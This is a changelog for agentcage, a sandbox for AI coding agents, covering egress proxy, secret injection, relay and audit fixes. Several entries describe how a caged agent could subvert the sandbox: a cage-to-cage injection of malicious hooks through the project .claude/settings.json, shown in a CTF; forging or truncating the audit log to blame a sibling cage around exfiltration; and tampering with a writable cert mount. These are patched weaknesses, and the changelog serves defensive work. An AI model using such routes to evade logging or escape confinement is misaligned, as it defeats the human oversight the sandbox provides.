- **`claude-code` workspace bind-mount no longer exposes the project-local `.claude/settings.json` to cage writes (cage→cage hooks-injection).** The same `${PROJECT_DIR}:/workspace:rw` bind-mount exposed the project-level `.claude/` to cage writes. Claude Code reads project-level `.claude/settings.json` on launch and honors its `hooks` block (shell commands run with tool privileges), so cage A could write a malicious `hooks.PreToolUse` and the next cage B's Claude Code would execute it on launch — a cage→cage hooks-injection chain proven across three cage generations in the CTF. The claude-code scaffold's `tmpfs:` block now overlays `/workspace/.claude/` with an empty, `noexec` tmpfs. This is the **project-level** `.claude/` under `/workspace`, not the cage's own `~/.claude` home (which holds `CLAUDE.md`, login creds, and in-cage settings, all intact); project-level Claude config/commands/subagents must be baked into the cage image. codex and pi were investigated and do not read an analogous project-local executable-config file (no `hooks`-equivalent block), so they get the `.git/hooks` mask only. Note: these tmpfs masks are honored by the container (rootless-podman) and `vm` backends; the `apple-container` backend does not yet honor `tmpfs:` entries (parity tracked in #120), so the masks are decorative there until that work lands. Closes #173.
- **SMTP relay audit log now records which RCPTs the upstream actually accepted vs rejected.** When the cage forwarded mail, every recipient that passed `recipient_allowlist` was written to the audit log with `decision: allowed`, even when the upstream host then refused a subset of the `RCPT TO`s (mailbox over quota, unknown user, greylisted). The relay still delivered only to the accepted set, but the audit `smtp_data` entry's `recipients` field listed all of the original recipients, so a forensic reader could not tell who actually received the message — the audit log asserted delivery to recipients the message never reached. `_UpstreamSmtp.deliver` now returns `(upstream_status, accepted, rejected)` and the `allowed` audit entry records only the upstream-accepted recipients in `recipients` plus the upstream-rejected ones in a new `recipients_rejected_upstream` field, so the audit trail reflects the true delivery outcome. Deferred follow-up from PR #86 (C3). Closes #224.
- **The SMTP relay now handles the RFC 4954 ``AUTH PLAIN`` continuation form.** The relay only recognised the inline form (`AUTH PLAIN <base64>`, token on the command line); a spec-strict client that sends bare `AUTH PLAIN` and waits for a `334` before sending the base64 token on the next line got a `502` instead, because the relay forged `235` immediately and then parsed the client's token line as an unknown command. The relay now detects the bare `AUTH PLAIN` (no inline token), sends `334`, reads the token line with the same idle-timeout read the `AUTH LOGIN` continuation already uses, and forges `235` afterward. The inline form is unchanged. Credentials are never forwarded upstream in either form — the relay already authenticated upstream with the real credentials at connect time, so the auth decision is identical for both forms. Deferred follow-up from PR #86. Closes #225.
- **`apple-container` proxy log files (audit/capture/proxy/dnsmasq) are no longer world-readable on the host.** The egress supervisor created `audit.jsonl`, `capture.jsonl`, `proxy.log` and `dnsmasq.log` inside the host bind-mounted per-cage logs dir (chmod 1777) with the daemons' default umask 022, so they landed at 0644 (dnsmasq.log 0664). virtiofs *identity-maps* the host owner into the cage guest, so the untrusted cage workload (uid 1000, "others") could read **and** forge/truncate the audit trail, capture bodies and DNS log — defeating `agentcage cage audit` as a forensic primitive and letting a malicious workload inject lines blaming a sibling cage before/after exfil. The supervisor now pre-creates each file at mode `0640` owned by its service user (`acproxy` for the mitmproxy logs, `acdns` for dnsmasq) before the daemon starts, using `setpriv --reuid` + `install -m 0640` so the file is owned by the right user at a restrictive mode from the instant it exists (no chmod-after-create race, no root-owned-0640 window). Opening for append preserves the 0640 mode, so the service keeps rw as the owner while "others" — the cage workload via virtiofs — get nothing. The 1777 *directory* mode is unchanged: the service users must still enter it and the sticky bit still prevents cross-uid deletion; what changed is the FILE modes. (#186)

## [0.32.0] - 2026-08-18

### Added

- **IMAP relays gained `policy.write_mode` and `policy.folder_denylist`.** The previous choice was binary — `readonly: true` blocks `MOVE`/`COPY`/`STORE` along with everything else, `readonly: false` permits `EXPUNGE` — which left no way to express the common case of letting an agent tidy a mailbox without ever destroying anything in it. `write_mode: organise` permits reads, `MOVE`, `COPY` and flagging, while refusing `EXPUNGE`, `UID EXPUNGE`, `CLOSE`, `APPEND`, `DELETE`, `RENAME`, the ACL/metadata setters, and any `STORE` that would **add** the `\Deleted` flag (removing it is allowed — that un-deletes). `CLOSE` is refused because RFC 3501 §6.4.2 makes it expunge `\Deleted` messages as a side effect, so blocking `EXPUNGE` alone would leave the destructive path open behind an innocuous verb; refusing the flag as well means an expunge reached by any other route has nothing to reap. `folder_denylist` names mailboxes that may never be selected and wins over `folder_allowlist`, matched case-insensitively because servers disagree on the case of special-use names and failing open is the wrong direction here. `CREATE` is permitted — the mode's test is "refuse what destroys, permit what is recoverable", and a new folder can be deleted again, whereas requiring the owner to hand-create every destination first defeats the purpose; `DELETE` and `RENAME` stay refused because one removes a folder and its contents and the other silently breaks server-side filters that name folders. Since `MOVE`/`COPY` destinations are not policed, `folder_denylist: [Trash]` with `write_mode: organise` yields an agent that can file mail into Trash but cannot open Trash to purge it. `readonly` keeps working and maps onto `write_mode` (`true` → `none`, `false`/absent → `full`); setting both to contradicting values is a config error rather than a precedence puzzle.

## [0.31.0] - 2026-08-18

### Added

- **Protocol relays can now reach an upstream whose certificate no public CA signed, via `upstream.ca_file`.** The relay built its upstream TLS context from the proxy container's system CA store with no override, so a relay could only ever point at a publicly-trusted mail host — a self-hosted server behind a private CA, or a local decrypting daemon like Proton Mail Bridge that mints its own self-signed certificate, was unreachable. `upstream.ca_file` is a path on the host (`~` and `$VARS` expanded); the CLI reads it at deploy time and hands the proxy the contents, because the relay runs inside the proxy container where a host path means nothing. proxy-config.yaml is rewritten on every deploy and restart path, so a regenerated certificate is picked up by `cage restart` with no config edit. A missing or non-PEM file fails the deploy rather than surfacing later as `certificate verify failed`. `upstream.ca_pem` accepts the same certificate inline for self-contained config; setting both is an error rather than a silent precedence rule. The certificate is **added** to the system store rather than replacing it, so one relay's private CA is never the reason another relay can't reach a normal mail host. `upstream.tls_servername` supplies the name checked against the certificate when the relay dials an IP literal that no certificate can name. Verification and hostname checking stay on in every configuration — there is deliberately no "skip verification" mode, since the relay hands the upstream real credentials. Any of these alongside `tls: false` is rejected at config load rather than silently ignored.


### Fixed

- **`cage audit` no longer returns nothing when podman puts the egress on a file log driver.** The audit reader was hard-wired to `journalctl --user -u <cage>-egress`, but podman only selects the `journald` driver when it can actually write there — which requires a conmon built with journald support — and falls back to `k8s-file` silently otherwise. Under that fallback the proxy stayed healthy, kept detecting and recording, and `cage audit` printed an empty stream: silent audit loss, with nothing anywhere to indicate the trail had gone missing. The container backend now reads back the driver podman actually chose and reads `podman logs` when the journal never received the output, keeping `journalctl` (which spans container recreation) wherever journald is in use. `--since` is applied post-parse on this path, matching how apple-container's tail-based reader has always handled it. `cage logs` hits the same wall and now warns, naming the `podman logs` command to use, rather than printing a near-empty stream. Surfaced by e2e `1.4b`/`8.8b` failing on GitHub's runners after their image stopped preinstalling podman.

## [0.30.0] - 2026-07-19

### Changed

- **The `secrets` inspector now defaults to `flag` on HTTP egress (was an unconditional hard block).** A leaked-credential pattern in an outbound HTTP request is now recorded in the audit log and forwarded rather than blocked with a 403. **Protocol relays (SMTP) still default to `block`** — an email body is a deliberate, operator-invisible exfil channel — and an explicit `secrets.action` in config overrides both defaults everywhere. Operators who relied on the old hard-block behavior on HTTP should set `secrets: { action: block }`. Unrecognized `action` values fall back to `flag`.


### Fixed

- **`agentcage secret rm` no longer bricks the next boot.** Removing a secret deleted the podman store entry but regenerated quadlets kept rendering `Secret=<cage>.<KEY>,type=env`, so the next egress start failed with `no secret with name or ID …` (start-limit-hit) until the value was re-set. `Secret=` emission is now store-aware at generation time: a directive is skipped only when the store entry is absent and nothing materializes it before container start. The same gate covers protocol-relay credentials and the cage container's direct `podman_secrets`.

## [0.29.1] - 2026-07-07


### Fixed

- **`cage create/update --pull` no longer fails when the cage's Containerfile builds on a `localhost/` base image.** Apple `container build --pull` re-resolves *every* `FROM` from a registry; a `localhost/` base (e.g. a two-stage scaffold whose cage image sits on a locally-built base) has no registry source, so BuildKit's resolver got `POSIXErrorCode 61 / Connection refused`. The apple-container backend now suppresses `--pull` for the staged-Containerfile build whenever any `FROM` references a `localhost/` ref — the same "never pull a local-only ref" philosophy already applied to the user image. `--no-cache` still forces a full rebuild, which is where a local base's freshness comes from. `--pull` is unchanged for genuinely-remote bases.

## [0.29.0] - 2026-06-30

### Added

- **The `secrets` inspector accepts an `action: block | flag` knob, matching the `entropy` and `content-type` inspectors.** A detected secret can now either hard-block (403, the default) or be flagged — recorded in the audit log while the request proceeds — so operators can run secret detection in observe-only mode (e.g. while triaging a noisy false positive) without disabling the whole defense-in-depth layer. Previously the only escape valves were disabling the inspector entirely (`enabled: false`) or per-secret `allow_to_domains` exemptions. The default behavior is unchanged: detected secrets still block.

## [0.28.0] - 2026-06-29

### Added

- **`ports.icmp.allow` knob gates outbound ICMP echo-request (`ping`).** A new boolean under `ports:` controls whether the egress installs the `filter:FORWARD -p icmp --icmp-type echo-request ACCEPT` rule. It is plumbed through both backends identically to the existing TCP/UDP port policy (`config.py` → `quadlets._effective_port_policy` siblings → `egress.container.j2` / apple-container metadata → `ALLOW_ICMP` env → `supervisor-egress.sh`).

### Changed

- **Outbound ICMP echo-request is now off by default (was unconditionally allowed).** `ping` from inside a cage previously worked unconditionally — the egress always installed an echo-request ACCEPT rule with no config knob. ICMP egress is now opt-in via `ports.icmp.allow: true`, matching the default-deny posture of every other protocol. When disabled, the default-deny `filter:FORWARD` policy drops outbound echo-request for **every** in-cage privilege level, including `agentcage cage exec --as-root` (which holds `CAP_NET_RAW` but routes through the egress sibling and cannot alter its FORWARD chain). Path-MTU discovery is unaffected — `fragmentation-needed` errors are `RELATED` to an existing flow and ride the `ESTABLISHED,RELATED` rule regardless. **Migration:** existing cages that rely on outbound `ping` must add `ports.icmp.allow: true` and re-run `agentcage cage update`.

## [0.27.1] - 2026-06-29


### Fixed

- **`agentcage run` now injects `--set-secret` values on apple-container.** `agentcage run` (and its `cage run` alias) staged apple-container secrets to the legacy `pending_secrets.json` plaintext file, but the apple-container backend re-stages secrets at `start()` from the cage's configured at-rest store — the macOS keychain under the default `auto` backend — and never reads `pending_secrets.json` unless the cage opted into the plaintext backend. With an unlocked login keychain the typed value was orphaned: the start-time lookup returned nothing and the cage warned `secret_injection env '…' not provided via --set-secret; placeholder will NOT be substituted`, so the agent failed to authenticate. `agentcage cage create` was unaffected because it already persisted apple-container secrets through the keychain; `run` was never migrated off the pre-keychain code path. `run` now routes apple-container secrets through the same store as `create` (VM `pending_secrets.json` and container host-Podman paths are unchanged). ([#288](https://github.com/agentcage/agentcage/pull/288))

## [0.27.0] - 2026-06-29

### Added

- **`agentcage cage run` is now the canonical command; `agentcage run` is a top-level alias of it.** `run` was the only cage lifecycle verb that lived outside the `cage` group, while its siblings (`create`, `exec`, `shell`, `logs`, `status`, …) all sit under `cage` with short top-level aliases. `run` now follows the same shape: the command is registered under `cage`, and `agentcage run` resolves to it via the existing `_BannerGroup` alias mechanism (shown as `run → cage run` in `agentcage --help`). No flags or behavior changed — `agentcage run <scaffold>` works exactly as before.

### Changed

- **`container.add_capabilities` no longer emits a "silently has no effect on apple-container" warning.** The warning fired on every default apple-container cage: every stock package-manager scaffold (ubuntu/debian/arch/openclaw) sets `add_capabilities` unconditionally for the *container* backend's package-install path, so an operator running `agentcage run ubuntu` saw the noise without having opted into anything. The field is genuinely inert on apple-container — the cage workload always runs as uid 1000 with an empty capability set (`cage-init.sh` Stage D capsh-`--drop=all`s before exec, and the backend never threads `add_capabilities` into `container run`) — but that inertness is harmless rather than a misconfiguration, so it doesn't warrant a warning on the common path. This mirrors the earlier tuning of the `read_only` / `tmpfs` warnings, which were narrowed for the same reason. (The warning's old text also referenced a non-existent "stage 90" from the retired single-VM supervisor.)


### Fixed

- **Corrected the `--as-root` docs/help — root cannot bypass the egress filter on apple-container.** The `agentcage run` / `cage exec` / `cage shell` `--as-root` help text, the `apple_container.py` module docstring, and `docs/explain/isolation-modes.md` all claimed that an `--as-root` (`container exec --user 0`) session "re-acquires `CAP_NET_ADMIN`" and could "rewrite its default route to skip the egress sibling" / "disable iptables and read injected secrets" — described as a known limitation of a "single-microVM architecture." None of this is true on the current 2-microVM backend with Apple `container` 1.0.0. An exec session is granted only the **default OCI capability set** (`CapEff` `a80425fb`, no `CAP_NET_ADMIN`), so as uid 0 `iptables -F` returns EPERM, `ip route replace/del default` returns "Operation not permitted," and non-allowlisted egress (arbitrary ports, direct `:53`, and HTTP to non-allowlisted hosts → 403) stays blocked while allowlisted traffic works. Verified end-to-end on a ubuntu cage. Docs now state that even root remains confined behind the egress sibling; no behavior changed.

## [0.26.0] - 2026-06-26

### Added

- **`agentcage run` accepts `--no-cache` and `--pull`, matching `agentcage cage create`.** Previously the only way to force a clean rebuild of a `run` cage's agent image was to manually `podman rmi` the `agentcage-scaffold-<name>` tag, because `run`'s scaffold build short-circuited on "image already exists". `--no-cache` now maps to `podman build --no-cache` (ignore the layer cache) and `--pull` to `--pull=always` (re-fetch the `FROM` base), and both bypass the skip-if-present check so a forced rebuild actually rebuilds.

### Changed

- **`--no-cache`/`--pull` now rebuild the egress image and the in-VM cage image, so the flags behave consistently across all three isolation backends.** Previously the `container` backend's `build_artifacts` accepted `--no-cache`/`--pull` but dropped them when building the shared `agentcage-egress` image, and the `vm` backend ignored them entirely (the egress build, the in-VM scaffold/cage build, and the direct image pull all ran cache-hot) — so `--no-cache`/`--pull` on those backends silently left stale egress/cage layers in place, contradicting their documented meaning. Both backends now forward the flags to every build/pull step inside their build path, matching what the `apple-container` backend already did. This affects `agentcage run`, `cage create`, and `cage update` alike.
- **`agentcage run` now fails fast on a missing required secret instead of starting a half-configured cage.** A `run` cage whose scaffold declared a `secret_injection` rule (e.g. claude-code's `ANTHROPIC_API_KEY`) that wasn't supplied via `--set-secret` or resolvable from a configured `source:` (`env:`/`cmd:`/`systemd-creds:`) previously had that rule silently stripped — the cage came up, the egress proxy forwarded the unswapped placeholder, and the agent failed to authenticate with no clear signal. `run` now runs the same pre-flight secret check as `cage create` (before saving any state, ahead of the volume-dir and port checks) and aborts with the list of missing keys and a ready-to-paste `agentcage run <scaffold> -s KEY=VALUE` hint. Every scaffold-declared secret is mandatory — there is no "optional secret" concept — so an agent that would otherwise authenticate without a key (e.g. claude-code via interactive OAuth `/login`) must be given one, or be launched from a persistent cage created with `agentcage init` whose config can be edited. On `vm`/`apple-container` hosts without host podman there's no secret store to check against, so the check is skipped, exactly as in `create`.


### Fixed

- **The egress — and with it the cage — crashed on every restart after the first, on hardened rootless podman (`default_capabilities = []`).** The egress quadlet ran an `ExecStartPre` that chowned the `agentcage-public-certs-<name>` volume mountpoint to `acproxy` (uid 200), mirroring the chown of the *private* certs volume. But unlike the private volume (written by mitmproxy *as* acproxy), the public-certs volume is written **only** by the supervisor, which runs as uid 0 and publishes the public CA cert with `install -m 0644` (`supervisor-egress.sh` Step E). On a host whose `containers.conf` sets `default_capabilities = []`, container uid 0 holds none of `CAP_DAC_OVERRIDE` / `CAP_FOWNER`, so once the directory was acproxy-owned the supervisor could no longer `unlink()` the existing cert to rewrite it — `install: cannot remove '/home/acproxy/public-certs/mitmproxy-ca-cert.pem': Permission denied`, exit 1, and systemd tore the dependent cage down. The first `cage create` came up (nothing to overwrite yet), but every subsequent `cage start` / `cage restart` / `cage update` (e.g. after editing a workspace mount path) failed. The chown is removed: the public-certs dir stays root-owned, the uid-0 supervisor overwrites it freely, and the `0644` cert is still world-readable for the cage's `:ro` `/certs` mount — so the cage→egress trust boundary (CTF F6/F9) is unaffected. The apple-container backend was never affected (it `chmod 1777`s the dir instead of chowning it). Regressed in 0.22.10 ([#211](https://github.com/agentcage/agentcage/issues/211)).

## [0.25.5] - 2026-06-26


### Fixed

- **The apple-container cage can no longer write to its `/certs` mount.** The cage workload received the public MITM CA cert directory at `/certs` as a **writable** `virtiofs` mount — the `container run` argv used `--volume {public_certs_dir}:/certs` without a `:ro` suffix, so a uid-1000 (`node`) workload could create, modify, or delete files under the directory holding the very CA cert it is told to trust via `SSL_CERT_FILE` / `NODE_EXTRA_CA_CERTS`. This was **not** a private-key exposure — only the public `mitmproxy-ca-cert.pem` lives there; the full mitmproxy dir with `mitmproxy-ca.pem` has been egress-only since 0.22.6 — but it gave the workload a host-backed persistence/tamper surface and violated the cage→egress trust boundary. The bind is now mounted `:ro`, matching the container/vm backend's `:/certs:ro,Z` (`cage.container.j2`); the egress sibling keeps its writable `public-certs` bind so it can still copy the public cert in. ([#275](https://github.com/agentcage/agentcage/issues/275))

## [0.25.4] - 2026-06-22


### Fixed

- **Cages start again on macOS with Apple's `container` CLI v1.0.0.** The 1.0.0 release reshuffled the `container inspect` JSON: the run **state** and the **networks** list — previously top-level fields (`status` == `"running"`, top-level `networks`) — are now nested under a `status` object (`status.state`, `status.networks`). The apple-container backend read the old locations, so `_wait_supervisor_ready` compared a dict to `"running"` and aborted the deploy with a spurious *"egress sibling exited before becoming ready"* (while the printed status literally said `state: 'running'`), `_container_ip` found no `networks` and `start()` raised *"could not resolve IP of \<name\>-egress"*, and `is_running` always returned `False` so `cage status`/`verify` misreported. Schema knowledge is now centralized in two helpers (`container_state` / `container_networks`) that prefer the nested 1.0 location and fall back to the pre-1.0 top-level fields; all three call sites route through them. Pre-1.0 `container` installs are unaffected.

## [0.25.3] - 2026-06-22


### Fixed

- **`agentcage run` no longer dies at startup on macOS hosts whose `/etc/resolv.conf` holds only a loopback resolver.** DNS auto-detection (`_host_dns_servers`) read `/etc/resolv.conf`, dropped loopback addresses (unreachable from inside containers), and — when nothing usable remained — fell back to systemd-resolved's `/run/systemd/resolve/resolv.conf`. That fallback is Linux-only. On a Mac running a local resolver (Cloudflare WARP, a corporate VPN client, dnsmasq, Little Snitch, etc.), `/etc/resolv.conf` points at `127.0.0.1`, the systemd path doesn't exist, and startup hard-failed with `Could not detect usable DNS servers`. macOS doesn't consult `/etc/resolv.conf` for resolution anyway (the file itself says so) — the source of truth is the System Configuration framework. Detection now falls back to `scutil --dns` on macOS, parsing the real upstream `nameserver[N]` entries (deduped, loopback dropped), before raising. Setting `dns_servers` explicitly in the config still bypasses auto-detection entirely.

## [0.25.2] - 2026-06-18


### Fixed

- **`cage start` / `cage restart` on the apple-container backend now self-heal missing unit metadata instead of dying with misleading advice.** The apple-container unit metadata (`~/.config/agentcage/apple-container/<name>.json`) is the argv recipe `start()` reads to assemble `container run`, but it's a *derived* file only `cage create`/`update`/`import` ever wrote — neither `cage start` nor `cage restart` (which is stop + start) ever regenerated it. If that file went missing while the cage registry (`cages/<name>/cage.yaml`) and built image were still intact (e.g. an interrupted update, or an out-of-band cleanup of the `apple-container/` dir), `start()` hard-failed with `apple-container unit metadata missing … run \`agentcage cage create <name>\` first` — but `cage create` *refuses* on an existing cage (`error: cage already exists, use update`), so following the hint just produced a second error. Both `cage start` and `cage restart` now regenerate and reinstall the unit metadata from the stored `cage.yaml` before bringing the cage up, giving apple-container the same "edits made while stopped take effect on next start" reconcile the container/vm path already had, and self-healing the missing-file case. The fallback error message in `start()` now points at `cage update` (the command that actually works).

## [0.25.1] - 2026-06-16


### Fixed

- **Fresh `claude-code`/`codex`/`pi` cages build again — the sandbox brief is now staged into the scaffold base-image build.** The brief feature added in 0.25.0 wired `AGENTS.md` staging into the deployment-dir build (`cage create`/`update`) but not into the scaffold base-image build that `agentcage init` and `agentcage run` run first. That build used the scaffold's own dir as its context, where the canonical brief (`scaffolds/AGENTS.md`, deliberately not shipped per-scaffold) is absent, so the Containerfile's `COPY AGENTS.md` failed with exit 125 and a fresh agent cage couldn't build at all. The scaffold base image is now built from a temp staged copy of the scaffold dir with the brief dropped in, matching the deployment-dir path. Cages built from the `openclaw` scaffold (e.g. via `cage create`) were unaffected.

## [0.25.0] - 2026-06-16

### Added

- **Scaffolds bake a "you are sandboxed" brief into each agent's memory file.** An agent waking up inside a cage has no built-in way to know it is sandboxed — so a blocked fetch or a placeholder-looking API key sends it down the wrong debugging path. The `claude-code`, `codex`, and `pi` scaffold images now bake a short brief into the agent's own memory file — `~/.claude/CLAUDE.md` (Claude Code), `~/.codex/AGENTS.md` (Codex), `~/.pi/agent/AGENTS.md` (Pi) — which each agent reads automatically. It's a scaffold feature, not a core one: where the brief lives and what format it takes is agent-specific. Delivered as a plain, writable, node-owned file — deliberately not a read-only mount over the agent's home dir (which would create it root-owned and break the agent's own auth/state writes, e.g. `claude login`) and not an `@import` (a Claude-Code-only directive) — so the same one-line `COPY` pattern works for every agent. There is a **single canonical brief** (`src/agentcage/scaffolds/AGENTS.md`); scaffolds `COPY AGENTS.md` but don't each ship a copy — agentcage stages the canonical brief into a scaffold's build context at build time (non-clobbering, only when the `Containerfile` references it). Edit the one file to change the brief everywhere, or drop the `COPY` line in a scaffold to disable.
- **`AGENTCAGE_VERSION` is now injected into the cage on the apple-container backend too.** The container/vm backends already baked it into `cage.container.j2`; apple-container now also passes `-e AGENTCAGE_VERSION=<version>` to `container run`, so an agent can detect at runtime that it is inside a cage (and which version) regardless of isolation mode.

## [0.24.1] - 2026-06-16


### Fixed

- **Secret-injection now reaches credentials carried base64-encoded inside `Authorization: Basic` headers (git over HTTPS).** git sends its credential as `Authorization: Basic base64("x-access-token:<placeholder>")`, so the placeholder never appears verbatim in the header and the literal-substring injector skipped it — a private `git pull`/`clone`/`ls-remote` went out carrying the literal placeholder and GitHub rejected it with `invalid credentials` (silently logged as `allowed` in the audit log; the failure was an auth rejection at GitHub, not a blocked request). A new base64-aware path decodes the `Basic` blob, substitutes the `user:pass`, and re-encodes — wired into the strict-mode injection loop, the per-rule `_find_placeholder` gate, and **all** redaction paths (so the real token can't leak base64-encoded into the world-readable `capture.jsonl`). Non-`Basic` and undecodable header values fall through to the existing literal behavior unchanged. The `token`/`Bearer` cleartext channel (REST clients, the `gh` CLI) was already handled and is unaffected.

## [0.24.0] - 2026-06-15

### Changed

- **Secret-injection placeholders now use the `agentcage:secret:<ENV>:<32 hex>` format** (e.g. `agentcage:secret:ANTHROPIC_API_KEY:9f3c1a7e8b204d56c1e0a4f7b2d8369a`) instead of the `{{placeholder_<env>_<16 hex>}}` brace form. The suffix is now 128 bits of entropy (was 64), and the `agentcage:secret:` prefix makes a placeholder self-identifying. `validate_config` (run by `cage create`/`update`/`edit`) now **warns when any `secret_injection` placeholder is not in the `agentcage:secret:*` form** — including the old brace form and arbitrary custom values — and points at `agentcage secret rotate-placeholders` to mint a conforming token. This is a warning, not a hard error: existing cages keep working unchanged (their stored placeholders are still matched verbatim), and explicit placeholders are still accepted for clients that validate credential format before sending. Newly generated placeholders (omitted `placeholder:`, scaffolds, `rotate-placeholders`, `secret set --declare`) all use the new format.

### Added

- **`agentcage secret rotate-placeholders <cage> [KEY ...]`** — mint fresh entropic placeholders for all (or only the named) `secret_injection` rules. Use it to retire a compromised placeholder or migrate a legacy static/guessable one (`{{GH_TOKEN}}`) to an entropic token. The new tokens are persisted to the stored `cage.yaml` and a running cage is restarted so the old placeholders stop injecting and the cage process picks up the new ones (a placeholder change can't apply zero-restart the way a value change can — the token is baked into the cage process's environment at start). Rotation fixes the live cage, not a `cage.yaml` tracked elsewhere: since an explicit non-empty `placeholder:` always wins, drop the `placeholder:` line from a source config you `cage update -c` from so agentcage owns and preserves the generated token.

## [0.23.0] - 2026-06-12

### Added

- **`secret set --declare [--placeholder P] [--inject-to D ...]` — a brand-new secret in one command, zero restart.** Declares the `secret_injection` rule (entropic placeholder, persisted to the stored cage.yaml), stores the value, stages it live, and converges the quadlets. New `cage exec` / `cage shell` sessions carry the placeholder immediately: exec argv now injects the *current* placeholders read from the stored config at exec time (container: `podman exec --env`; vm: same through `limactl shell`; apple-container: `env(1)` chain after the setpriv wrap), so secrets declared after the cage container started are usable in a fresh session with no restart — PID 1's env follows on the next restart via the `EnvironmentFile=` channel. Plain `secret set` of an undeclared key now says it stored an inert orphan and points at `--declare`.

### Changed

- **`secret set` / `secret rm` converge the quadlet unit files without restarting.** After every set/rm the cage's quadlets are regenerated from the stored config and reinstalled (daemon-reload only; running containers untouched, network octet pinned from metadata as in `cage update`), so a crash-restart or reboot always boots consistent with `cage.yaml` — including `Secret=`/staging lines for secrets declared live. Live-channel detection now inspects the **running** egress container's mounts (not the installed unit files, which may be newer than the container); pre-feature cages take one restart that adopts the converged units, and subsequent secret changes go live. `cage edit` does the same convergence when `secret_injection` changes and explains exactly what is live vs. what needs a restart.
- **`secret set` / `secret rm` on a running cage now apply live — zero restart (container/vm backends).** The new value is re-staged into the egress's tmpfs file channel (`podman unshare` write, value via stdin) and `proxy-config.yaml`'s mtime is bumped; the proxy hot-reloads on the next request and its secret injector now prefers staged files over the process environment (which is frozen at container creation — the old reason a restart was needed). `secret rm` stages an empty tombstone so injection/redaction stop immediately instead of resurrecting the stale env value. Neither container is recreated; already-running cage processes keep their environment. Cages deployed before the staging channel fall back to the old restart behavior with a hint (one `cage update` adopts it); apple-container keeps restart-on-set for now.

- **Secret material moved out of the quadlet unit files (zero-restart groundwork).** Cage placeholders are no longer baked `Environment=` lines: the cage quadlet now reads a derived env-file (`<state>/<name>/cage-env/placeholders.env`, regenerated together with `proxy-config.yaml` on every deploy and restart) via `EnvironmentFile=`, and bind-mounts the directory read-only at `/run/agentcage/env`. Podman re-reads the file at container creation, so **a placeholder change now applies with a plain `cage restart`** — previously it required a full `cage update` quadlet regeneration. On the egress side, declared secret values are additionally staged at every start as 0600 files in a per-cage tmpfs dir (`%t/agentcage/<name>/secrets`, i.e. `$XDG_RUNTIME_DIR`), mounted read-only into the egress **only** at `/home/acproxy/secrets` — the same path the proxy's existing file fallback (built for apple-container) already reads. This file channel is what upcoming releases use to apply `secret set` without restarting anything; staging is non-fatal on podman < 4.7 (no `secret inspect --showsecret`), where the `Secret=` env channel still carries boot-time values. The VM backend pushes a VM-local copy of `placeholders.env` (Lima's reverse-sshfs caching would hide host rewrites), and apple-container's `start()` now reads placeholders from the live stored config instead of the metadata snapshot — restart parity across all three backends. Existing cages keep working; the new delivery shape applies on their next `cage update`.
- **Secret-injection placeholders are now entropic by default.** `secret_injection` rules may omit `placeholder:` — agentcage generates `{{placeholder_<env_lowercase>_<16 hex chars>}}` (64 bits of entropy) and persists it into the cage's stored config the first time the rule is deployed (`cage create`, `cage update -c`, `cage edit`, `agentcage run`). The token is carried over by `env` name on subsequent updates, so it stays stable for long-running cage processes. Rationale: the proxy substitutes placeholders as literal strings, so a guessable placeholder like `{{GH_TOKEN}}` is an accidental-substitution hazard — outbound content that legitimately contains that text (template files, docs, CI config) would get the real secret injected into it. Explicit `placeholder:` values remain fully supported (some clients validate credential format before sending); `validate_config` now warns when an explicit placeholder uses the bare `{{ENV_NAME}}` convention. All bundled scaffolds generate entropic placeholders at render time, and `agentcage secret list` grew a `PLACEHOLDER` column so the generated token is discoverable. Existing cages are untouched — their stored placeholders keep working as-is.


### Fixed

- **`secret rm` now also deletes the systemd-creds blob.** On hosts where `secret set` auto-encrypts with systemd-creds, `secret rm` only removed the podman store entry and left the `.cred` blob in the state dir — the egress's decrypt `ExecStartPre` then resurrected the "removed" secret (store entry, staged value, active injection) on the next start. `secret rm` also no longer errors on a secret set live on a running cage whose store entry hasn't materialized yet (it only does so at egress start on creds hosts). Note: restarting a cage after `secret rm` without re-setting a value still fails to boot the egress (pre-existing, now tracked in #262); re-run `secret set` to recover.

## [0.22.22] - 2026-06-06


### Fixed

- **container/vm: egress DNS no longer breaks split-horizon / Tailscale-MagicDNS upstreams (regression from 0.22.21).** 0.22.21's transparent-DNS work rebuilt the egress mitmproxy `/etc/resolv.conf` as the default-route gateway followed by the `dns_servers` piped through `sort -u`. The `sort -u` discarded the operator's deliberate `dns_servers` order, so a public resolver (`1.1.1.1`/`8.8.8.8`) could land ahead of a split-horizon one (e.g. a Tailscale `100.100.100.100` that alone resolves a `*.ts.net` MagicDNS homeserver). Because glibc `getaddrinfo` queries nameservers sequentially and stops at the first definitive answer, the public resolver's `NXDOMAIN` killed resolution and the cage 502'd every request to the internal upstream (`[Errno -2] Name or service not known`); a dead default-route gateway (CNI / older podman, no aardvark-dns) additionally stalled every lookup the full glibc timeout. mitmproxy's resolver now points at the egress's **own dnsmasq** instead of a flat upstream list — dnsmasq forwards each allowlisted apex to the gateway *and* the `dns_servers` in parallel (`--all-servers`, now unconditional) and prefers a positive answer over a public resolver's `NXDOMAIN`, so split-horizon names resolve, host-tracking is preserved, and a dead gateway adds no latency. `getaddrinfo` still checks `/etc/hosts` first, so the e2e upstream mock is unaffected.
- **openclaw scaffold: restore the `/app/node_modules/openclaw` self-reference symlink on openclaw 2026.6+ base images.** The scaffold links `/app` (package name `openclaw`) under `node_modules` so a bundled extension's `import "openclaw/..."` resolves to the running openclaw root. openclaw 2026.6 now ships a *real* (hoisted, often older — e.g. `2026.5.28` under a `2026.6.1` root) `/app/node_modules/openclaw` directory, which `ln -sfn` cannot overwrite, so the symlink was silently never created and `import "openclaw"` resolved to the stale nested copy. The scaffold now `rm -rf`s the path before linking, so the symlink always points at the single running version. Fixes the E2E Phase 8.7 regression (red on `master` since the base image rebuilt).

## [0.22.21] - 2026-06-04

### Changed

- **Secret injection is strict by default — credential-bearing headers only.** The proxy substitutes a placeholder for its real secret value only when the placeholder appears in a credential-bearing request header — one whose name contains `auth`, `key`, or `token` (case-insensitive). That single heuristic covers `Authorization`, `x-api-key` (Anthropic), `api-key` (Azure), `x-goog-api-key` (Google), `private-token` (GitLab), `x-subscription-token` (Brave), and virtually every other API's auth header without hard-coding vendor names. Placeholders left in the URL/query string, the request body, or a non-credential header pass through unchanged, confining credentials to the auth channel and keeping them out of bodies that may be logged or echoed. (The initial cut of this feature matched only `Authorization`, which broke header-key APIs such as Anthropic's `x-api-key`: requests went out carrying the literal placeholder and were rejected with `401 invalid x-api-key`.)
